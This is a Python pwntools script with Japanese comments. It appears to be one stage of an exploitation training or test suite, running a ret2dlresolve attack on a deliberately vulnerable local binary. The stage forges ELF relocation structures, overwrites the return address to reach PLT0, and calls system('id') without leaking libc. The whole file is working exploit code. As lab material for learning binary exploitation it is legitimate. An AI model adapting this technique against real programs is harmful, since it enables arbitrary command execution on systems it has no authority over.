"""exploit_dl.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""ret2dlresolve（x64 / qemu 越し）。aarch64 の Lv21 と対。

題材は `hello_dl`（`-no-pie -fno-stack-protector -fcf-protection=none
-Wl,-z,relro,-z,lazy`、Partial RELRO）。**libc のアドレスを1つも漏らさずに**
`system` を呼ぶ段階。仕掛けはこう。

1. 1回目の `read(0, stage, 1024)` で、偽の `Elf64_Sym` / `Elf64_Rela` /
   シンボル名 `system` を `.bss` の stage に置く（pwntools の
   `Ret2dlresolvePayload(data_addr=stage)` が組み立てる）
2. 2回目の `read(0, buf, 512)` で戻り先を `<PLT0>` に差し替える。PLT0 は
   `push [got+8]`（= link_map）→ `jmp [got+16]`（= _dl_runtime_resolve）なので、
   スタックに置いたリロケーション番号から偽の Rela を引き、`system` を解決して
   呼んでくれる
3. 引数（コマンド文字列）は `system` の第1引数として RDI に来る

前提が3つある。No PIE（PLT0 のアドレスを固定にする）、Partial RELRO
（`.dynamic` の書き換えを許す）、それに **IBT を切る**こと。Ubuntu の gcc は既定で
`-fcf-protection` を渡すので、`.plt.sec` ができて PLT0 の形（push / jmp の2命令）が
変わる。`-fcf-protection=none` を明示して、`objdump` で PLT0 が
`push [got+8] ; jmp [got+16]` になっていることを確かめてから撃つ。

成功の判定は、`system` に渡したコマンドの出力（`uid=` と DLRESOLVE_X64_OK）。
libc のベースは最後まで分からないまま（リーク無し）で通るのがこの段階の主張。
"""




BIN = "hello_dl"
OFF_RIP = 264            # buf[256] + 保存 rbp[8]


def main():
    elf = ELF(binary(BIN), checksec=False)
    stage = elf.symbols["stage"]

    dl = Ret2dlresolvePayload(
        elf,
        symbol="system",
        args=["id; echo DLRESOLVE_X64_OK"],
        data_addr=stage,
    )
    rop = ROP(elf)
    rop.ret2dlresolve(dl)
    chain = rop.chain()
    payload = b"A" * OFF_RIP + chain

    print(f"stage={stage:#x} plt0={elf.get_section_by_name('.plt').header.sh_addr:#x} "
          f"chain={len(chain)}B payload={len(payload)}B dl_payload={len(dl.payload)}B")

    # 1 回目の read(1024) を**ちょうど 1024 バイト**で埋める。こうすると 2 回目の
    # read(512) と入力が混ざらない（負荷の高い並列実行で 1 発勝負だと、
    # まとめて届いた 2 通が 1 回目の read に飲まれて落ちることがあった）。
    staged = dl.payload.ljust(1024, b"\x00")
    for attempt in range(1, 4):
        io = spawn(BIN, no_aslr=False)
        io.send(staged)          # 1) stage に偽のリロケーション一式（1024 バイト）
        time.sleep(0.3)
        io.send(payload)         # 2) 戻り先を PLT0 に
        io.shutdown("send")
        out = io.recvall(timeout=6).decode(errors="replace")
        rc = io.poll()
        io.close()

        if "uid=" in out and "DLRESOLVE_X64_OK" in out:
            print(stage_marker(21))
            return 0
        log.info(f"{attempt} 回目は失敗（rc={rc}、出力 {len(out)} バイト）")
    print("失敗: 3 回とも system に到達しなかった")
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
